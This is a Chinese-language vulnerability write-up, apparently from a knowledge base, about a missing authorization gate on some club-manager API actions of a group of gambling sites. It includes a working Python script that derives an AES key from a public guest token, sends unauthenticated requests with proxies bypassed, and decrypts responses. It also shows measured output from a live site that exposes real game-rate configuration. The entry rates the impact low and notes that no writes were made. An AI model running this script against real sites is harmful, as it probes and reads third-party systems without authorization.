# /hall/api/club/manager 站点模式门（41150）逐 action 漏挂

## 一句话结论

同族博彩站群 `/hall/api/club/manager/*` 的站点模式门是**逐 action 挂载**而非族级：
`info` / `setting` / `apply` / `uploadFile` 恒定被 `41150「现金模式站点不支持俱乐部功能」`兜住（200 / 98B），
但 `applyInfo`(POST) / `isApplyOpen`(GET) / `gameRate`(GET) **不在门内**，零账号零 Cookie、`token` 请求头整字段删除后被 club-manager 微服务受理，
返回 `200 + X-Env-Go-Biz-Club: 0 + code:1`。`applyInfo` 回吐俱乐部申请内部 DTO 空骨架，`gameRate` 回吐**真实**游戏费率配置。

> 复用口径：**拿到某个 action 的 41150 只说明「这一叶在门」，不等于「这个命名空间关死」。club/manager 必须逐 action 差分。**

## 危害边界（如实，别夸大）

- `applyInfo` 回吐的主体字段**全为空/0**：`clubName` / `memberAcc` / `clubHost` / `applyRemark` / `clubLogo` 空串，`applyTime` / `approvalTime` / `applyResult` = 0。
  → **不是他人真实俱乐部数据，无 PII、无资金影响。**
- 决定性反证：改 body 写全字段类型错配，响应仍与空体逐字节同形 ⇒ **body 从未被解析，768B 是静态空骨架模板**。
  所以这是「读面门位缺失 + DTO 结构泄露」，**不是 IDOR**。
- 真实泄露物 = ① 俱乐部申请内部 DTO 的完整字段名与结构；② 业务阈值 `minMargin=100` / `marginMode` / `totalMargin` 口径；③ 三档 `gameType` 开关骨架。
- `gameRate` 额外回吐真实运营配置：`clubPlatformId` 1-4 的 `gameRate` 与 `isOpen`、`marginMode`（值为实库，随站点运营变化）。
- 站点级 `isApplyOpen=false`（申请入口关闭）⇒ 读面可达，不是申请流程可用。
- 未建俱乐部、未改配置、未上传文件、未做任何写生效。定级 **low**。

## 前置条件

1. 零账号 / 零 Cookie / 无会员会话；`token` 请求头**整字段删除**（不是填空串、不是填随机值）。
2. 目标必须是**同后端 /hall/api 网关域**（叶响应带 `X-Env-Go-Biz-*`），不是主站前端域。
3. **必须直连**：`requests` 用 `Session()` + `trust_env=False` + `verify=False`；`curl` 用 `-sk --noproxy '*'`。
   该族 host 对平台采集代理常 `TLS UNEXPECTED_EOF` / `RemoteDisconnected`，走代理 = 全阴性假结论。
4. 站点匿名公开下发的静态 guest token（**只用于派生 k1，非身份载体**）：
   `GET /hall/api/gohal/getSysInfo?siteCode=<n>&os_type=4` → `data.token`。
   `k1 = md5(token + md5(token).hexdigest())[2:18]`（16 字节 ASCII）。
5. 头族：`siteCode:<n>` / `domain:<主站前端域>` / `platformType:5` / `currency:CNY` / `language:zh` / `x-version:<站点版本>` / `x-data-mode:plain|chipher`。
6. 串行 ≥2s，单发不重试。

## 复现脚本

```python
#!/usr/bin/env python3
# pip install pycryptodome requests
import json, base64, hashlib, uuid, time, requests
from Crypto.Cipher import AES
requests.packages.urllib3.disable_warnings()

HOST   = "https://<api_domain>"          # 同后端 /hall/api 网关，不是主站前端域
SITE   = "<siteCode>"
DOMAIN = "<主站前端域>"
IV     = b"5421698523412578"
UA     = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

S = requests.Session(); S.trust_env = False; S.verify = False

def hdr(mode, token=None):
    h = {"siteCode": SITE, "domain": DOMAIN, "platformType": "5", "currency": "CNY",
         "language": "zh", "x-version": "<站点版本>", "devicetype": "PC_Windows",
         "x-device": "0-1", "x-object-id": str(uuid.uuid4()),
         "Origin": "https://" + DOMAIN, "Referer": "https://" + DOMAIN + "/",
         "User-Agent": UA, "Accept": "*/*", "x-data-mode": mode}
    if token: h["token"] = token
    return h

def k1_of(t):
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, k):                              # ZeroPadding，不是 PKCS7
    p = json.dumps(obj, separators=(",", ":")).encode()
    p += b"\x00" * (16 - len(p) % 16)
    return base64.b64encode(AES.new(k, AES.MODE_CBC, IV).encrypt(p)).decode()

def dec(txt, k):
    raw = base64.b64decode(txt.strip().strip('"'))
    p = AES.new(k, AES.MODE_CBC, IV).decrypt(raw)
    i = p.rfind(b"}"); p = p[:i + 1] if i >= 0 else p
    return json.loads(p.decode("utf-8", "replace"))

def sha16(obj):
    obj = dict(obj); obj.pop("time", None)
    return hashlib.sha256(json.dumps(obj, sort_keys=True, separators=(",", ":")).encode()).hexdigest()[:16]

def envs(r):
    return {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}

# 0) 匿名静态 guest token（只派生 k1）
r = S.get(HOST + "/hall/api/gohal/getSysInfo?siteCode=%s&os_type=4" % SITE, headers=hdr("plain"), timeout=25)
TOKEN = r.json()["data"]["token"]; K = k1_of(TOKEN)
print("[token]", TOKEN, "k1=", K.decode()); time.sleep(2)

# A 阴性对照：随机 action → 应 404 / 9B "Not Found" 且无 x-env
r = S.post(HOST + "/hall/api/club/manager/qaRnd%s" % uuid.uuid4().hex[:8],
           headers={**hdr("plain"), "Content-Type": "application/json"}, data="{}", timeout=25)
print("[A]", r.status_code, len(r.content), envs(r), r.text[:40]); time.sleep(2)

# B 门位基线：info → 应 200 / 98B {"errorCode":41150,...} + X-Env-Go-Biz-Club:0
r = S.post(HOST + "/hall/api/club/manager/info",
           headers={**hdr("plain"), "Content-Type": "application/json"}, data="{}", timeout=25)
print("[B]", r.status_code, len(r.content), envs(r), r.text[:120]); time.sleep(2)

# C 决定性一发：applyInfo 空体 → 应 200 / 768B + x-env，解出 code:1 完整申请 DTO
r = S.post(HOST + "/hall/api/club/manager/applyInfo",
           headers={**hdr("plain"), "Content-Type": "application/json"}, data="{}", timeout=25)
d = dec(r.text, K)
print("[C]", r.status_code, len(r.content), envs(r), "sha16=", sha16(d)); print(json.dumps(d, ensure_ascii=False)[:400]); time.sleep(2)

# D 反证：全字段类型错配，若 body 被解析应报类型错；实测仍 768B 且 sha16 与 C 相同 ⇒ body 不被解析
bad = {"clubName": {"a": [1, 2, 3]}, "clubId": "qa000000zz", "marginMode": "NOT_A_NUMBER", "clubGameToggleList": "x"}
r = S.post(HOST + "/hall/api/club/manager/applyInfo",
           headers={**hdr("chipher"), "Content-Type": "text/plain"}, data=enc(bad, K), timeout=25)
d = dec(r.text, K)
print("[D]", r.status_code, len(r.content), envs(r), "sha16=", sha16(d)); time.sleep(2)

# E 另外两个同族缺门读叶
for path in ("/hall/api/club/manager/isApplyOpen", "/hall/api/club/manager/gameRate"):
    r = S.get(HOST + path, headers=hdr("plain"), timeout=25)
    print("[E]", path, r.status_code, len(r.content), envs(r))
    print("    ", json.dumps(dec(r.text, K), ensure_ascii=False)[:500]); time.sleep(2)
```

## 实测回显（siteCode=2958，2026-11-13，零账号、token 头整字段删除）

| # | 请求 | 回显 | 读法 |
|---|---|---|---|
| A | `POST /hall/api/club/manager/qaRnd8f3a91cd` `{}` | `404 / 9B` `Not Found`，**无任何 x-env-*** | 逐 action 注册，排除通配放行 / 伪 200 |
| B | `POST /hall/api/club/manager/info` `{}` | `200 / 98B` `{"errorCode":41150,"code":0,"msg":"现金模式站点不支持俱乐部功能"}` + `X-Env-Go-Biz-Club: 0` | 同命名空间**在门**，且已穿网关进业务层 |
| C | `POST /hall/api/club/manager/applyInfo` `{}` | `200 / 768B` + `X-Env-Go-Biz-Club: 0`，解 `code:1` 完整 DTO | **命中：缺门** |
| D | `POST /hall/api/club/manager/applyInfo` chipher 全字段类型错配 | `200 / 768B`，sha16 与 C **相同** | **body 不被解析 ⇒ 静态空骨架** |
| E1 | `GET /hall/api/club/manager/isApplyOpen` | `200 / 108B` + x-env，解 `{"code":1,"data":{"isApplyOpen":false}}` | 第二条缺门读叶 |
| E2 | `GET /hall/api/club/manager/gameRate` | `200 / 536B` + x-env，解真实费率 | 第三条缺门读叶（读实库） |

门位矩阵（同 run、同头族、同空体）：

- **在门**：`POST info|setting|apply|uploadFile` → `200 / 98B` `{"errorCode":41150,"msg":"现金模式站点不支持俱乐部功能"}`
- **不在门**：`POST applyInfo` → `200/768B code:1`；`GET isApplyOpen` → `200/108B`；`GET gameRate` → `200/396B~536B`
- **DTO 层（不是门）**：`POST queryUnique` → `200 / 68B` `{"errorCode":41150,"msg":"参数异常"}`（文案同码不同义，别误判）

`applyInfo` 回吐的 DTO（主体字段全空）：

```json
{"code":1,"msg":"返回成功","data":{
  "clubName":"","clubNameStyle":{"fontSizeType":0,"textColor":"","outlineColor":"","isBold":false,"isItalic":false},
  "clubLogo":"","clubLogoIndex":"","logoType":0,"pureLogo":"","memberAcc":"","applyTime":0,"approvalTime":0,
  "clubHost":"","clubSelectDomains":null,"applyRemark":"","marginMode":0,"totalMargin":"0","minMargin":"100",
  "applyResult":0,"applyRejectRemark":"","clubDomainActiveStatus":[],
  "clubGameToggleList":[{"gameType":1,"isOpen":false},{"gameType":2,"isOpen":false},{"gameType":3,"isOpen":false}]}}
```

`gameRate` 回吐的真实运营配置（同站，2026-11-13；原轮 396B 无 toggle 段，说明配置随运营变化、读的是实库）：

```json
{"code":1,"data":{
  "clubGameToggleList":[{"gameType":1,"isOpen":true},{"gameType":2,"isOpen":true},{"gameType":3,"isOpen":true}],
  "gameSetting":[{"clubPlatformId":1,"gameRate":20,"isOpen":true},{"clubPlatformId":2,"gameRate":10,"isOpen":true},
                 {"clubPlatformId":3,"gameRate":20,"isOpen":true},{"clubPlatformId":4,"gameRate":20,"isOpen":true}],
  "marginMode":0}}
```

五形态零梯度（applyInfo，归一化去 `time` + sort_keys 紧凑 JSON 后同 sha16）：

| 形态 | 结果 |
|---|---|
| P1 plain + `{}` + token 头删除 | 200 / 768B |
| P2 plain + `{}` + 公开静态 guest token | 200 / 768B，与 P1 逐字节同形 ⇒ 不依赖 guest token |
| P3 chipher ZeroPadding `{}` | 200 / 768B ⇒ 信道也不是变量 |
| P4 chipher + 合成主体 `{clubId:999999999,userId:999999999,clubName:"qa…"}` | 200 / 768B |
| P5 chipher + 全字段类型错配 | 200 / 768B，sha16 同 P1 |

## 判据（必须同时成立）

1. 阴性对照：`/club/manager/qaRnd<rand>` → `404 / 9B "Not Found"` 且**无 `x-env-*`**。无此条不能排除整段通配放行。
2. 门位基线：`POST /club/manager/info` 空体 → `200 / 98B` `errorCode:41150` + `X-Env-Go-Biz-Club: 0`。
3. 候选叶：HTTP `200` **且** 响应头含 `X-Env-Go-Biz-Club: 0`（只有 200 不够——网关 410099 也是 200 但不带 x-env）**且**解密 `code:1`。
4. 影响定档：改了字段类型仍与空体同字节 ⇒ body 不被解析，只能报「DTO 结构/阈值泄露」；若字段由空翻非空或出现他人主体数据，则升级为 IDOR。

## 失败时的常见原因（按概率排序）

1. **走了代理** → `TLS UNEXPECTED_EOF` / `RemoteDisconnected`，全阴性。必须 `--noproxy '*'` / `trust_env=False`。
2. **打错域** → 主站前端域 `/hall/api/*` 回 SPA 404 / 310B；要打同后端 api_domain 网关。
3. **`token` 头填了随机假值** → 网关 `410099「当前设备已被登出」` 且无 x-env。要证零凭据应**整字段删除**。
4. **密文体用错** → 本族标准为 `AES-128-CBC + ZeroPadding + 裸 base64 + Content-Type: text/plain`；用 PKCS7 在会解析 body 的叶上会落「解析包异常」。注意 `applyInfo` 本身不解析 body，信封对它无效，别用它验证信封。
5. **k1 派生错** → 必须 `md5(token + md5(token).hexdigest())[2:18]`，不是 `md5(token)`、也不是完整 hexdigest。token 从 `getSysInfo` 的 `data.token` 取。
6. **只发一发就下结论** → 缺门结论必须同时有 41150 基线和 404 对照。
7. **把 41150 当全族收口** → 见 kb#531 / kb#533 / kb#571：那都是某站某轮的族级观测，不能跨站照搬。

## 证伪条件

1. `qaRnd<rand>` 也回 200 且带 `x-env-*` ⇒ 逐 action 注册结论失效（实测 404/9B 无 x-env）。
2. `applyInfo` 任一形态出现非 768B 字节档、或字段由空翻非空 ⇒ 存在主体绑定/真实数据读取，应升级（实测 5/5 同形）。
3. `info` 的 200/98B 41150 不复现 ⇒ 门位差分为假（实测固定文案逐发复现）。

## 关联条目

- **kb#29313**（siteCode=1522，同型第 1 实例，含完整脚本）：该条明确标注两个未闭环项，本条已闭环 —— ① token 头整字段删除后仍 768B 且与 guest token 档逐字节同形（真零凭据）；② 全字段类型错配仍同 sha16（静态空骨架）。
- **kb#531 / kb#533**（negative）：「club/manager 恒 41150」「club 族全线收口」是按族下的结论，本条与 kb#29313 都是反例，口径应改为按 action 判。
- 与 `/hall/gameApi/v1/hall/club/*`（第二网关、71000021 模块状态门）是不同网关不同门，独立缺陷。

## 证据落盘

`/root/artex/data/tasks/246/i147439/{run.py,run2.py,run3.py,run4.py,result.json}`（2026-11-13，14 发，串行 ≥1.8s，零账号零 Cookie，仅投空体与不可路由合成值 999999999 / qa…）。